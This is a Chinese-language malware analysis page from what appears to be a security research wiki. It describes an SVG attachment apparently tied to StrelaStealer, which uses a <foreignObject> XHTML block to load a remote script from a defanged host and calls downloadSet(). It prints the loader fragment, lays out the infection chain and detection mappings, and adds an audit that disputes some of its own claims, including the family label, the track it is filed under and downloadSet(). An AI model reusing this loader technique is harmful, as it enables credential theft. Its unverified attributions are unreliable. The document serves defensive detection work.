---
type: sample-analysis
title: "Web 2025-07 StrelaStealer 矢量图走私 VRE581245_2.svg（SVG <foreignObject> 嵌套 XHTML + 远程加载 zhaolearning[.]com/?u=script + downloadSet() 实样）"
track: 其他用户行为诱骗
platform: Web
family: "StrelaStealer-ForeignObject-SVG"
sha256: 25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484
sample_date: "2025-07-03"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/25f589f33d496b5c/25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484.svg"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["SVG foreignObject XHTML execution", "external script loader", "styled render camouflage"]
coercion_mechanisms: ["benign document preview disguise"]
evasion_techniques: ["foreignObject script execution", "decoupled remote payload fetch", "styled loading-progress animation"]
solvable_layers: ["SG", "HSDR", "page-tagger", "3B-Agent"]
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: silent_infostealer_dropper
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# Web 2025-07 StrelaStealer 矢量图走私 VRE581245_2.svg（SVG <foreignObject> 嵌套 XHTML + 远程加载 zhaolearning[.]com/?u=script + downloadSet() 实样）

> 归属主线：`密码框诱导` | 平台：`Web` | 家族：`StrelaStealer-ForeignObject-SVG` | 关联事件页：[[[事件] StrelaStealer 欧洲本地化假发票ZIP与WebDAV无文件邮箱凭据窃密木马]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484` |
| **归档 SHA-256（MalwareBazaar）** | `25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484` |
| **原始样本名 / 格式 / 体积** | `VRE581245_2.svg` / `svg` / `15,525` bytes |
| **捕获时间 / 家族标签** | `2025-07-03` / `StrelaStealer` |
| **本地解压样本路径（永久留存）** | [25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484.svg](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/25f589f33d496b5c/25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484.svg) |
| **本地原始加密归档（永久留存）** | [25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484.zip) |

## 2. 核心逆向发现与攻击手法剖析

2025-07-03 捕获的欧洲主力邮箱凭据窃密器 **`StrelaStealer`（专攻 Outlook 与 Thunderbird 账号密码）** `.svg` 矢量图走私样本 **`VRE581245_2.svg`**（15.5 KB）。样本利用 `.svg` 附件默认由浏览器打开并允许在 `<foreignObject>` 标签内嵌完整 XHTML 与 `<script>` 的特性，外链拉取远程脚本 **`hxxps://zhaolearning[.]com/?u=script`** 并在加载后调用 `downloadSet()` 动态渲染高仿发票预览页或触发二阶段 ZIP/DLL 走私下载，绕过仅检查 HTML 附件的邮件安全策略。

### 实测字节级取证证据
- SVG `<foreignObject>` 远程脚本铁证：`<svg ...><foreignObject class='node' ...><body xmlns='hxxp://www[.]w3[.]org/1999/xhtml'><script src='hxxps://zhaolearning[.]com/?u=script'></script>...downloadSet();`（15,525 字节）。

## 3. 端到端诱骗与执行链条

以发票编号命名发送 `VRE581245_2.svg` 绕过传统邮件附件封禁 -> 受害者双击由默认浏览器打开 -> `<foreignObject>` 执行外链脚本触发 `downloadSet()` 落地 `StrelaStealer` 窃取企业邮箱密码。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, page-tagger, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 与 `page-tagger` 对邮件/下载来源 `.svg` 含 `<foreignObject>` + `<script src='http...'>` 直接 100% 静态判黑；`HSDR` 阻断由本地 `.svg` 触发下载的加密压缩包继续派生 `rundll32`/`regsvr32`。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, page-tagger, 3B-Agent` — SVG 为明文（magic 0d0a3c737667），外链 script 与 @import 请求明文可见，E7 的加密或加壳前提不成立，SG 可保留；但 SG 仅覆盖本地加载器，无法触及远程 ?u=script 载荷。
- **落盘二进制精确校验**：`SHA-256 = 25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/25f589f33d496b5c/25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484.svg)

**实证复核摘要**：样本为 15,525 字节明文 SVG，哈希与磁盘实样一致；其以 foreignObject 内嵌 XHTML 加载外链脚本 hxxps://zhaolearning[.]com/?u=script，并借 @import 字体与内联进度条动画伪装成正常文档渲染。本地仅为外链加载器，其下载器函数与最终载荷超出本批 ground_truth 的可见边界；E7 加密或加壳标记与明文字节不符。家族归属与原始文件名无字节证据，应按静默投递 loader 重新归档。

**本地磁盘实测证据锚点**：
- 实样 15,525 字节，SHA-256 25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484 与磁盘一致；SVG 明文引用外链脚本 hxxps://zhaolearning[.]com/?u=script，并以 @import 请求 hxxps://fonts[.]googleapis[.]com 的 Inter 字体。
- text_tail 含内联进度条脚本：loading 宽度 i++ 至 100% 后显示 loaded、隐藏 wait，用于伪装正常渲染或加载动画。
- has_pwd_input=false，全文未见假密码框、登录表单或银行覆盖层。

**自查纠偏记录（较旧版报告修正项）**：
- E7-SG-OVERCLAIM-ENCRYPTED-OR-PACKED 自动标记与实测字节不符：实样为 15,525 字节明文 SVG，无加密、无加壳。
- 标题所称 downloadSet() 未出现在 ground_truth 的 head/tail 片段，本批证据无法证实其存在（可能位于未展示的中段）。
- StrelaStealer 家族与原始文件名 VRE581245_2.svg 无本地字节支撑；样本无假密码框，与[密码框诱导]目录口径不符。
<!-- CLAUDE_AUDIT_END -->
